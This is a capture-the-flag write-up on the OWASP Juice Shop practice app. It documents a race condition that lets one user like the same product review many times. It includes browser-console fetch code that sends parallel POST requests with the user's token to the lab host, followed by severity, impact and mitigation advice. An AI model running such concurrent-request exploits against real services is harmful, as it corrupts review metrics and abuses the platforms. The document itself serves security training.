## methodology

### Steps followed
1. Navigate to any product page with reviews at `/#/search`
2. Open browser console (F12)
3. Get a review ID from the reviews displayed on the product page:
 ```javascript
 fetch('https://ctf.juice.cyber.epitest.eu/rest/products/1/reviews')
    .then(r => r.json())
    .then(d => console.log(d.data[0]._id))
```
4. Craft multiple POST requests to like the same review:
```javascript
  const reviewId = 'uanAWfA8HMzFWLy7b'

fetch('https://ctf.juice.cyber.epitest.eu/rest/products/reviews', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'Authorization': `Bearer ${localStorage.getItem('token')}`
  },
  body: JSON.stringify({ id: reviewId })
})

fetch('https://ctf.juice.cyber.epitest.eu/rest/products/reviews', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'Authorization': `Bearer ${localStorage.getItem('token')}`
  },
  body: JSON.stringify({ id: reviewId })
})

fetch('https://ctf.juice.cyber.epitest.eu/rest/products/reviews', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'Authorization': `Bearer ${localStorage.getItem('token')}`
  },
  body: JSON.stringify({ id: reviewId })
})
```
5. Execute all requests simultaneously to exploit the timing window
6. Multiple likes are registered for the same review

### Techniques used
- **Timing Attack**
- **Authentication Token Reuse**

### Tools used
- Web Browser
- Browser Console
- Fetch API
- JavaScript await

## vulnerabilities

### Vulnerability type
- **BrokenAntiAutomation**

### Affected components
- Product review like endpoint (`/rest/products/reviews`)
- Review like counter system
- Like verification logic

### Severity level
- **$$\color{#FCE83A}{\text{Medium}}$$**: Allows manipulation of review popularity metrics

## risks

### Business impact
- **Reputation manipulation**: Reviews can appear more popular than they actually are
- **Trust erosion**: Users lose confidence in review authenticity
- **Metric corruption**: Analytics become unreliable

## actions

### Risk mitigation strategies
- Implement proper database locking mechanisms
- Validate like uniqueness at database level
- Remove artificial delays

### Remediation fixes
- Use database constraints to ensure uniqueness
- Remove artificial timing delays from like processing
- Add rate limiting per user for like actions

### Best security practices
- Never rely on artificial delays for security or data integrity
- Implement proper database locking and transactions
- Use database constraints
- Rate limit user actions to prevent abuse
- Monitor for unusual patterns of concurrent identical requests
- Regular security audits
- Test all critical paths with concurrent request scenarios
